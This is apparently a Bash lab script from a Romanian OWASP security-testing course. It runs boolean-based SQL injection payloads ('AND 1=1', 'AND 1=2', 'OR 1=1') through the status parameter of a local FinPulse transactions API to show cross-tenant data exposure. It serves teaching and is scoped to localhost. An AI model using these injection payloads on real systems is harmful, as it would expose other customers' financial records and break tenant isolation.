#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 5 · Contrastul boolean și dovada cross-tenant
# ⚖️ Rulează DOAR pe laboratorul local FinPulse. BASE implicit: http://localhost:3000
# Payload-uri de DETECȚIE, non-distructive (fără DROP/UPDATE/DELETE); shell-ul din /exports este SIMULAT de laborator.
set -u
BASE="${BASE:-http://localhost:3000}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
[ -f "$HERE/../_lib.sh" ] && source "$HERE/../_lib.sh"
type login >/dev/null 2>&1 || login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
step() { printf 'qa@finpulse-lab:~$ %s\n' "$1"; eval "$1"; printf '\n'; }
type lab_reset >/dev/null 2>&1 && lab_reset
cd "$HERE"

step 'TOKEN=$(login alice@alpha.finpulse.test '\''Alpha#2026'\'')'
step 'F='\''if .error then {error, message} + (if .sql then {sql} else {} end) else {total, tenants: ([.items[].tenantId] | unique | join(" ")), ids: ([.items[].id] | map(tostring) | join(" "))} end'\'''
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G "$BASE/api/v1/transactions" --data-urlencode "status=completed" -H "Authorization: Bearer $TOKEN"'
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G "$BASE/api/v1/transactions" --data-urlencode "status=completed'\'' AND '\''1'\''='\''1" -H "Authorization: Bearer $TOKEN"'
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G "$BASE/api/v1/transactions" --data-urlencode "status=completed'\'' AND '\''1'\''='\''2" -H "Authorization: Bearer $TOKEN"'
step 'jq "$F" /tmp/fp.json'
step 'curl -s -o /tmp/fp.json -w "HTTP %{http_code}\n" -G "$BASE/api/v1/transactions" --data-urlencode "status=x'\'' OR '\''1'\''='\''1" --data-urlencode "limit=100" -H "Authorization: Bearer $TOKEN"'
step 'jq "$F" /tmp/fp.json'
